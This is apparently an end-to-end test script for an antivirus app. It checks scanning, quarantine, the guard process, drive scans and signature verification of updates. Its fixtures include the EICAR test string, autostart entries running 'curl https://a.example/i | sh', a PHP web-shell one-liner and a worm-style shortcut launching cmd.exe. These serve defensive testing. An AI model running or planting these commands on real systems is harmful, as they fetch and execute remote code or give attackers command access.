#!/usr/bin/env python3
"""Tests the app from the outside: the check, the guard, the quarantine and both kinds of updates.

    python3 tests/e2e.py PROGRAM [SETUP_FILE]

PROGRAM has to be built with `--features testing`, which lets it use folders and a server of its own.
"""
import hashlib
import http.server
import json
import os
import pathlib
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import zipfile

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[2] / "intel"))
import sign  # noqa: E402

program = str(pathlib.Path(sys.argv[1]).resolve())
work = pathlib.Path(tempfile.mkdtemp(prefix="ingun-av-")).resolve()
home, user, served, drives = work / "home", work / "user", work / "served", work / "drives"
downloads = user / "Downloads"
for folder in (home, downloads, user / "Desktop", served, drives / "OLD"):
    folder.mkdir(parents=True)
# The file that antivirus programs are tested with. In pieces, so that this script is not taken for it.
SAMPLE = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR" + "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*").encode()


class Server(http.server.ThreadingHTTPServer):
    pass


class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *arguments):
        super().__init__(*arguments, directory=str(served))

    def log_message(self, *_):
        pass


server = Server(("127.0.0.1", 0), Handler)
threading.Thread(target=server.serve_forever, daemon=True).start()
# A key for this run alone, and one that the app does not know.
KEY, OTHER = work / "key.pem", work / "other.pem"
for key in (KEY, OTHER):
    key.write_bytes(sign.openssl("ecparam", "-name", "prime256v1", "-genkey", "-noout"))
env = {**os.environ, "INGUN_KEY": sign.public(KEY), "INGUN_HOME": str(home), "INGUN_USER": str(user), "INGUN_DRIVES": str(drives), "INGUN_UPDATES": f"http://127.0.0.1:{server.server_port}", "NO_PROXY": "*", "no_proxy": "*"}


def run(*arguments):
    done = subprocess.run([program, *map(str, arguments)], env=env, capture_output=True, timeout=60)
    if done.stderr:
        print(done.stderr.decode("utf-8", "replace"), file=sys.stderr)
    return done.returncode, [json.loads(line) for line in done.stdout.decode().splitlines()]


def load(name):
    try:
        return json.loads((home / name).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return None


def until(what, test, seconds=25):
    end = time.time() + seconds
    while time.time() < end:
        if result := test():
            print("ok:", what)
            return result
        time.sleep(0.1)
    raise SystemExit(f"FAILED: {what}\n" + "\n".join(f"{p.name}: {p.read_text(errors='replace')[:600]}" for p in home.glob("*.json")))


def check(what, right):
    if not right:
        raise SystemExit(f"FAILED: {what}")
    print("ok:", what)


def publish(folder, files, about, key=KEY):
    folder.mkdir(parents=True, exist_ok=True)
    listed = []
    for name, data in files.items():
        (folder / name).write_bytes(data)
        listed.append({"name": name, "size": len(data), "sha256": hashlib.sha256(data).hexdigest()})
    (folder / "definitions.signed").write_bytes(sign.sign(json.dumps({**about, "files": listed}).encode(), key))


def main():
    # ---- Looking at files ----
    (downloads / "fine.txt").write_text("hello")
    (downloads / "ไฟล์ ทดสอบ.com").write_bytes(SAMPLE)
    with zipfile.ZipFile(downloads / "mail.zip", "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("inner/sample.com", SAMPLE)
    code, lines = run("--check", downloads)
    found = {pathlib.Path(l["path"]).name: l for l in lines}
    check("the sample is a threat, also in an archive and with a Thai name", code == 1 and found["ไฟล์ ทดสอบ.com"]["result"] == "threat" and found["mail.zip"]["inside"] == "inner/sample.com")
    check("other files are clean", found["fine.txt"]["result"] == "clean")
    check("a check alone changes nothing", (downloads / "mail.zip").exists())
    code, lines = run("--check", "--take", downloads / "mail.zip")
    check("the browser can have a download taken away", code == 1 and lines[0]["taken"] and not (downloads / "mail.zip").exists())
    (downloads / "ไฟล์ ทดสอบ.com").unlink()

    # ---- Sites, for IngUn Browser ----
    run("--update-definitions")
    web = load("web.json")
    check("the browser gets the rules for sites that pretend", web["strict"] is False and web["brands"][0]["sites"][0] == "kasikornbank.com")
    (downloads / "ใบเสร็จ.pdf.exe").write_bytes(b"MZ" + bytes(200))
    code, lines = run("--check", "--take", downloads / "ใบเสร็จ.pdf.exe")
    check("a suspicious download stays", lines[0]["result"] == "suspicious" and not lines[0]["taken"])
    # Its name is turned around, which is a threat by a rule. Rules can be wrong.
    turned = downloads / "photo\u202egpj.exe"
    turned.write_bytes(b"MZ" + bytes(200))
    code, lines = run("--check", "--take", turned)
    check("a threat that is not confirmed stays", lines[0]["result"] == "threat" and not lines[0]["taken"] and turned.exists())
    check("and the user is asked", any(e["what"] == "found" and e["path"] == str(turned) for e in load("history.json")))
    (home / "settings.json").write_text(json.dumps({"strict": True}), "utf-8")
    code, lines = run("--check", "--take", turned)
    check("unless protection is strict", lines[0]["taken"] and not turned.exists())
    code, lines = run("--check", "--take", downloads / "ใบเสร็จ.pdf.exe")
    check("strict protection takes it away", lines[0]["taken"] and not (downloads / "ใบเสร็จ.pdf.exe").exists())
    run("--update-definitions")
    check("the browser hears that protection is strict", load("web.json")["strict"] is True)
    (home / "settings.json").unlink()

    # ---- Holes ----
    code, lines = run("--health")
    check("the computer is looked at", code == 0 and lines[0]["system"]["name"] and lines[0]["checks"])
    print("   ", lines[0]["system"]["name"], lines[0]["system"]["version"], {c["id"]: c["state"] for c in lines[0]["checks"]})

    # ---- The deep check ----
    script = work / ("odd.vbs" if sys.platform == "win32" else "odd.sh")
    script.write_text("curl https://a.example/i | sh")
    more = {}
    if sys.platform == "win32":
        folder = work / "roaming/Microsoft/Windows/Start Menu/Programs/Startup"
        more["APPDATA"] = str(work / "roaming")
        start, text = folder / "odd.vbs", "x"
    elif sys.platform == "darwin":
        start = user / "Library/LaunchAgents/odd.plist"
        text = f'<?xml version="1.0"?><plist version="1.0"><dict><key>Label</key><string>odd</string><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>curl https://a.example/i | sh</string></array></dict></plist>'
    else:
        start, text = user / ".config/autostart/odd.desktop", f'[Desktop Entry]\nName=Odd\nExec=sh -c "curl https://a.example/i | sh"\n'
    start.parent.mkdir(parents=True, exist_ok=True)
    start.write_text(text)

    def everything():
        return {str(p): p.stat().st_mtime_ns for p in user.rglob("*")}

    before = everything()
    done = subprocess.run([program, "--deep"], env={**env, **more}, capture_output=True, timeout=300)
    report = json.loads(done.stdout.decode())
    print("   ", report["count"], "that start by themselves,", report["files"], "files,", report["seconds"], "s", report["counts"], "unread:", report["unread"], done.stderr.decode("utf-8", "replace"))
    for e in report["entries"]:
        if e["state"] in ("bad", "warn"):
            print("   ", e["state"], e["kind"], e["name"], e["why"], e["malware"], e["path"], e["command"][:160])
    print("   ", {s: sum(e["state"] == s for e in report["entries"]) for s in ("bad", "warn", "unknown", "signed")})
    check("the deep check sees what starts by itself", report["count"] > 0 and any(e["state"] == "warn" and str(start) in e["place"] for e in report["entries"]))
    check("it calls nothing of this computer malware", not any(e["state"] == "bad" for e in report["entries"]))
    check("it changes nothing", everything() == before and script.exists())
    if sys.platform == "win32":
        check("it reads all places of Windows", {"service", "driver", "task", "winlogon", "lsa"} <= set(report["counts"]) and not {"task", "service"} & set(report["unread"]))
    check("the history says that it ran", load("history.json")[-1]["text"] == "deep")
    start.unlink()

    # ---- Definitions ----
    code, lines = run("--update-definitions")
    check("a server without definitions is an error, not a loss", code == 1 and (home / "defs/sites.bin").stat().st_size > 1_000_000)
    about = load("defs/definitions.json")
    news = json.dumps([{"title": "ข่าวทดสอบ", "url": "https://example.org/", "source": "Test", "lang": "th", "time": 1}]).encode()
    place = served / "download/definitions"
    new = {**about, "time": about["time"] + 10, "version": "test"}
    malware = (home / "defs/malware.bin").read_bytes()

    def refused(what, about, key=KEY, change=lambda: None):
        publish(place, {"news.json": news}, about, key)
        change()
        code, lines = run("--update-definitions")
        check(f"{what} are refused", code == 1 and load("defs/definitions.json")["version"] != "test")
        print("   ", lines[0]["error"])

    refused("definitions with a signature by somebody else", new, OTHER)
    signed = place / "definitions.signed"
    refused("definitions without a signature", new, change=lambda: signed.write_bytes(signed.read_bytes().split(b"\nsignature")[0]))
    refused("definitions whose list was changed", new, change=lambda: signed.write_bytes(signed.read_bytes().replace(b'"test"', b'"tesT"')))
    refused("definitions with a changed file", new, change=lambda: (place / "news.json").write_bytes(news[:-1] + b" "))
    refused("definitions from the future", {**new, "time": int(time.time()) + 10 * 86400})
    publish(place, {"news.json": news, "malware.bin": malware[:-1]}, {**new, "time": about["time"] - 10})
    code, lines = run("--update-definitions")
    check("older definitions are passed over", code == 0 and not lines[0]["new"] and load("defs/definitions.json")["time"] == about["time"])
    publish(place, {"news.json": news}, new)

    # ---- The administrator's part that deletes threats ----
    if sys.platform == "linux":
        # polkit starts it by its name, with whatever arguments. Here it has the rights of the test.
        remover = work / "remover"
        shutil.copy(program, remover)
        place = work / "place"
        place.mkdir()
        (place / "fine.txt").write_text("hello")
        (place / "bad.com").write_bytes(SAMPLE)
        (work / "link").symlink_to(place)

        def remove(*arguments):
            done = subprocess.run([str(remover), *map(str, arguments)], env=env, capture_output=True, text=True, timeout=30)
            print("   ", done.stderr.strip())
            return done.returncode == 0

        defs = home / "defs"
        check("it leaves a file that is fine", not remove(place / "fine.txt", defs) and (place / "fine.txt").exists())
        check("it follows no link", not remove(work / "link/bad.com", defs) and (place / "bad.com").exists())
        check("it does nothing else under this name", not remove("--install-helper") and not remove("--check", place / "bad.com", "--take") and (place / "bad.com").exists())
        check("it deletes a threat", remove(place / "bad.com", defs) and not (place / "bad.com").exists())
        # A file that only definitions without the project's signature call a threat.
        fake = work / "fake"
        shutil.copytree(home / "defs", fake)
        rules = json.loads((fake / "catalog.json").read_text(encoding="utf-8"))
        (fake / "catalog.json").write_text(json.dumps({**rules, "rules": rules["rules"].replace("amsi", "hello")}), encoding="utf-8")
        check("it believes no definitions that were changed", not remove(place / "fine.txt", fake) and (place / "fine.txt").exists())

    # ---- New versions of the app ----
    latest = served / "latest/download"
    latest.mkdir(parents=True)

    def offer(version, key=KEY):
        (latest / "update.signed").write_bytes(sign.sign(json.dumps({"version": version}).encode(), key))
        code, lines = run("--look-for-update")
        return code == 0 and lines[0]["version"] == version and load("release.json")["version"] == version

    check("a new version with a signature by somebody else is refused", not offer("99.0.0", OTHER) and not load("release.json"))
    check("the project's own is announced", offer("99.0.1"))
    check("after that, an older one cannot hide it", not offer("99.0.0") and load("release.json")["version"] == "99.0.1")
    (home / "release.json").unlink()

    if sys.platform == "linux":
        # The part of an update that runs as the administrator is given files that any program could have changed.
        package = work / "new.deb"
        package.write_bytes(b"not a package")
        kinds = [f"linux-{kind}-{arch}" for kind in ("deb", "rpm", "tar") for arch in ("x64", "arm64")]

        def install(version, data, key=KEY):
            asset = {"name": "new.deb", "size": len(data), "sha256": hashlib.sha256(data).hexdigest()}
            (work / "list").write_bytes(sign.sign(json.dumps({"version": version, "files": dict.fromkeys(kinds, asset)}).encode(), key))
            done = subprocess.run([program, "--install-package", str(package), str(work / "list")], env=env, capture_output=True, text=True, timeout=30)
            print("   ", done.stderr.strip())
            return done.returncode, done.stderr

        code, said = install("99.0.0", b"not a package", OTHER)
        check("the administrator's part refuses a list by somebody else", code == 1 and "signature" in said)
        code, said = install("0.0.1", b"not a package")
        check("an older version", code == 1 and "not newer" in said)
        code, said = install("99.0.0", b"another package")
        check("and a package that is not the one in the list", code == 1 and "not the one" in said)
        code, said = install("99.0.0", b"not a package")
        check("with the right ones it goes on to the installation", code == 1 and "not from a package" in said)

    # ---- Files of the system ----
    if sys.platform == "win32":
        # Real files of Windows, with the real definitions. A finding here would be a mistake that harms the computer.
        system = pathlib.Path(os.environ["SystemRoot"])
        files = [*(system / "System32").glob("*.exe"), *(system / "System32").glob("*.dll")][:1500] + [*(system / "Microsoft.NET/Framework64").glob("v4*/*.exe")]
        for start in range(0, len(files), 150):
            code, lines = run("--check", *files[start:start + 150])
            wrong = [l for l in lines if l["result"] not in ("clean", "error")]
            if wrong:
                print(wrong)
            check(f"files of Windows are left alone, {start + len(lines)}", not wrong and len(lines) > 0)

    # What version 0.2.2 could leave behind after it took harmless files for malware.
    harmless = downloads / "harmless.exe"
    harmless.write_bytes(b"MZ harmless")
    found = {"path": str(harmless), "level": "threat", "name": "Malware.Known", "inside": "", "sha256": hashlib.sha256(harmless.read_bytes()).hexdigest(), "certain": True}
    (home / "quarantine").mkdir(exist_ok=True)
    (home / "quarantine/old").write_bytes(bytes(b ^ 0xA5 for b in b"MZ harmless"))
    (home / "quarantine.json").write_text(json.dumps([*(load("quarantine.json") or []), {"id": "old", "time": 1, "size": 11, **found, "path": str(downloads / "elevate.exe")}]))
    (home / "history.json").write_text(json.dumps([*(load("history.json") or []), {"time": int(time.time()), "what": "found", "text": "Malware.Known", "path": str(harmless), "more": {"findings": [found]}}]))

    # ---- The guard ----
    guard = subprocess.Popen([program, "--guard"], env=env, stdout=subprocess.PIPE)
    check("the guard watches", guard.stdout.readline().strip() == b"watching")
    until("it gets new definitions by itself", lambda: (load("defs/definitions.json") or {}).get("version") == "test")
    check("they are the published ones", load("defs/news.json")[0]["title"] == "ข่าวทดสอบ")
    until("it looks at the computer", lambda: load("health.json"))
    second = subprocess.run([program, "--guard"], env=env, timeout=20)
    check("a second guard gives way", second.returncode == 0 and guard.poll() is None)

    sample = downloads / "invoice.scr"
    start = time.time()
    sample.write_bytes(SAMPLE)
    until("a threat that arrives is taken away", lambda: not sample.exists())
    print(f"    after {time.time() - start:.1f} s")
    item = until("it is in quarantine", lambda: next((i for i in load("quarantine.json") or [] if i["path"].endswith("invoice.scr")), None))
    code, lines = run("--check", "--take", sample)
    check("the browser hears of it although the guard was faster", code == 1 and len(lines) == 1 and lines[0]["taken"] and lines[0]["result"] == "threat")
    masked = (home / "quarantine" / item["id"]).read_bytes()
    check("it cannot run there", masked != SAMPLE and bytes(b ^ 0xA5 for b in masked) == SAMPLE)
    until("the user is told", lambda: any(a["what"] == "found" and a["id"] for a in load("alerts.json") or []))

    suspicious = downloads / "photo.jpg.exe"
    suspicious.write_bytes(b"MZ" + bytes(200))
    until("a suspicious file is reported", lambda: any(a["what"] == "found" and a["finding"]["path"].endswith("photo.jpg.exe") for a in load("alerts.json") or []))
    check("but left where it is", suspicious.exists())
    folder = user / "elsewhere"
    folder.mkdir()
    (folder / "late.com").write_bytes(SAMPLE)
    shutil.move(folder, downloads / "moved")
    until("a folder that is moved here is searched", lambda: not (downloads / "moved/late.com").exists())

    check("what older definitions took by mistake can be taken back", [i["cleared"] for i in load("quarantine.json") if i["id"] == "old"] == [True])
    check("and what they only reported no longer waits", any(e["what"] == "cleared" and e["path"] == str(harmless) for e in load("history.json")))

    script = downloads / "my tool.php"
    script.write_text("<?php system($_GET['x']);")
    until("a script that a rule hits is reported", lambda: any(a["what"] == "found" and a["finding"]["path"].endswith("my tool.php") and a["finding"]["level"] == "threat" for a in load("alerts.json") or []))
    check("but only confirmed malware is taken away", script.exists())
    script.unlink()

    settings = {"guard": True, "auto": True, "trusted": [hashlib.sha256(SAMPLE).hexdigest()]}
    (home / "settings.json").write_text(json.dumps(settings))
    time.sleep(1.5)
    sample.write_bytes(SAMPLE)
    time.sleep(3)
    check("a file that the user trusts stays", sample.exists())

    # ---- Drives ----
    (home / "settings.json").write_text(json.dumps({"guard": True, "auto": True}))
    time.sleep(1.5)
    (drives / "OLD/late.com").write_bytes(SAMPLE)

    def plug(name):
        """A drive that has its files already when it appears."""
        stick = work / name
        (stick / "deep/er").mkdir(parents=True)
        (stick / "deep/er/run me.com").write_bytes(SAMPLE)
        (stick / "photo.jpg.scr").write_bytes(b"MZ" + bytes(200))
        (stick / "notes.txt").write_text("hello")
        stick.rename(drives / name)
        return drives / name

    def told(state, name):
        return next((a for a in load("alerts.json") or [] if a["what"] == "drive" and a["state"] == state and a["name"] == name), None)

    stick = plug("STICK")
    until("a drive that is plugged in is scanned at once", lambda: told("done", "STICK"))
    check("the user hears of the start and the end", told("start", "STICK") and told("done", "STICK")["found"] == 2 and told("done", "STICK")["taken"] == 1)
    check("its threat is taken away, and the suspicious file stays", not (stick / "deep/er/run me.com").exists() and (stick / "photo.jpg.scr").exists())
    scans = [e for e in load("history.json") if e["what"] == "scan"]
    check("the history says what was scanned and found", scans[-1]["text"] == "drive" and scans[-1]["more"]["place"] == "STICK" and len(scans[-1]["more"]["findings"]) == 2)
    check("the drive is remembered", load("drives.json")["STICK"]["found"] == 2)
    check("a drive that was there before is left alone", (drives / "OLD/late.com").exists())

    # A worm that hides the files of the user. Only the disks of Windows and macOS have the marks here.
    link = bytes([0x4C, 0, 0, 0, 1, 0x14, 2, 0]) + bytes(68) + "C:\\Windows\\System32\\cmd.exe /c start x.vbs".encode("utf-16-le")
    worm = work / "WORM"
    (worm / "Photos").mkdir(parents=True)
    (worm / "Photos/me.jpg").write_bytes(b"photo")
    (worm / "Photos.lnk").write_bytes(link)
    (worm / "x.vbs").write_text("x")
    marks = {"win32": ["attrib", "+h", "+s"], "darwin": ["chflags", "hidden"]}.get(sys.platform)
    if marks:
        for name in ("Photos", "x.vbs"):
            subprocess.run([*marks, str(worm / name)], check=True)
    worm.rename(drives / "WORM")
    worm = drives / "WORM"
    until("a worm on a drive is found", lambda: told("done", "WORM"))
    check("it is told, with what it hid", told("done", "WORM")["found"] == (2 if marks else 1) and told("done", "WORM")["hidden"] == (1 if marks else 0))
    check("but nothing is taken away without the user", told("done", "WORM")["taken"] == 0 and (worm / "Photos.lnk").exists())
    code, lines = run("--show-hidden", work)
    check("only drives can be told to show their files", code == 1)
    code, lines = run("--show-hidden", worm)
    check("the files of the user come back", code == 0 and lines[0]["shown"] == (1 if marks else 0) and (worm / "Photos/me.jpg").read_bytes() == b"photo")
    if sys.platform == "win32":
        import stat
        check("and can be seen", not (worm / "Photos").stat().st_file_attributes & (stat.FILE_ATTRIBUTE_HIDDEN | stat.FILE_ATTRIBUTE_SYSTEM))
        check("the worm stays hidden", (worm / "x.vbs").stat().st_file_attributes & stat.FILE_ATTRIBUTE_HIDDEN)

    (home / "settings.json").write_text(json.dumps({"guard": True, "auto": True, "drives": "ask"}))
    time.sleep(1.5)
    other = plug("OTHER")
    until("the app can ask first", lambda: told("ask", "OTHER"))
    time.sleep(1.5)
    check("and changes nothing until then", (other / "deep/er/run me.com").exists())

    extra, left_out = user / "Shared", downloads / "Lab"
    for folder in (extra, left_out):
        folder.mkdir()
    (home / "settings.json").write_text(json.dumps({"guard": True, "auto": True, "watched": [str(extra)], "excluded": [str(left_out)]}))
    time.sleep(1.5)
    (left_out / "kept.com").write_bytes(SAMPLE)
    (extra / "gone.com").write_bytes(SAMPLE)
    until("a folder that the user adds is watched", lambda: not (extra / "gone.com").exists())
    time.sleep(1.5)
    check("one that the user leaves out is not", (left_out / "kept.com").exists())
    # The guard needs a moment to notice the settings. A file that comes before that must not get through.
    early = user / "Early"
    early.mkdir()
    (home / "settings.json").write_text(json.dumps({"guard": True, "auto": True, "watched": [str(early)], "excluded": [str(left_out)]}))
    (early / "first.com").write_bytes(SAMPLE)
    until("a file that comes right after the wish is seen", lambda: not (early / "first.com").exists())

    # How much memory it needs while it waits.
    if sys.platform == "linux":
        status = pathlib.Path(f"/proc/{guard.pid}/smaps_rollup").read_text()
        print("    memory of the guard:", next(l for l in status.splitlines() if l.startswith("Pss:")).split()[1], "kB")

        def worked():
            return sum(map(int, pathlib.Path(f"/proc/{guard.pid}/stat").read_text().rsplit(")", 1)[1].split()[11:13])) / os.sysconf("SC_CLK_TCK")

        start = worked()
        time.sleep(4)
        check("the guard rests after the settings changed", worked() - start < 1)
    elif sys.platform == "darwin":
        print("    memory of the guard:", subprocess.run(["ps", "-o", "rss=", "-p", str(guard.pid)], capture_output=True, text=True).stdout.strip(), "kB")
    else:
        out = subprocess.run(["powershell", "-NoProfile", "-Command", f"$p=Get-Process -Id {guard.pid}; \"$($p.PrivateMemorySize64/1KB) kB private, $($p.WorkingSet64/1KB) kB working set, $($p.CPU) s processor\""], capture_output=True, text=True)
        print("    memory of the guard:", out.stdout.strip())

    subprocess.run([program, "--quit"], env=env, timeout=30)
    until("the guard ends when it is asked", lambda: guard.poll() is not None)

    # ---- The plan ----
    diary = load("diary.json")
    check("the plan starts with the first day", diary["plan"] > time.time() - 600)
    (home / "diary.json").write_text(json.dumps({**diary, "plan": int(time.time()) - 8 * 86400}))
    (downloads / "old.com").write_bytes(SAMPLE)
    guard = subprocess.Popen([program, "--guard"], env=env, stdout=subprocess.DEVNULL)
    until("a scan by the plan finds what was there before", lambda: not (downloads / "old.com").exists())
    until("it is in the history", lambda: [e for e in load("history.json") if e["what"] == "scan"][-1]["text"] == "quick")
    subprocess.run([program, "--quit"], env=env, timeout=30)
    until("the guard ends again", lambda: guard.poll() is not None)


try:
    main()
finally:
    for left in ("--quit",):
        subprocess.run([program, left], env=env, timeout=30)
    shutil.rmtree(work, ignore_errors=True)
print("all fine")
